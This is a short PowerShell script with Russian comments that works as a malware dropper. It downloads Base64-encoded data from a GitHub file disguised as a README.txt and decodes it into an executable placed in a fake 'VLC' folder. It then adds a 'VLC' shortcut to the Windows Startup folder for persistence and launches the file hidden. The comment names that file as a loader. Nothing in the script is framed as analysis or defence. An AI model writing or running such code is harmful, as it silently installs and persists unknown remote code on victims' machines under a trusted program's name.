# 1. Настройки путей
$localAppData = [Environment]::GetFolderPath("LocalApplicationData")
$vlcDir = Join-Path $localAppData "VLC"
$exePath = Join-Path $vlcDir "new.exe"
$startupDir = [Environment]::GetFolderPath("Startup")
$lnkPath = Join-Path $startupDir "VLC.lnk"

# 2. Создаем папку VLC
if (-not (Test-Path $vlcDir)) {
    New-Item -ItemType Directory -Path $vlcDir -Force | Out-Null
}

# 3. Скачиваем Base64 из README.txt
$url = "https://github.com/MaryyDEV/LavvTool/raw/refs/heads/main/README.txt"
try {
    $b64 = (New-Object Net.WebClient).DownloadString($url)
    $bytes = [Convert]::FromBase64String($b64)
    [System.IO.File]::WriteAllBytes($exePath, $bytes)
} catch {
    exit
}

# 4. Создаем ярлык в Автозагрузке
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($lnkPath)
$Shortcut.TargetPath = $exePath
$Shortcut.WorkingDirectory = $vlcDir
$Shortcut.WindowStyle = 7
$Shortcut.Save()

# 5. Запускаем загрузчик
Start-Process -FilePath $exePath -WindowStyle Hidden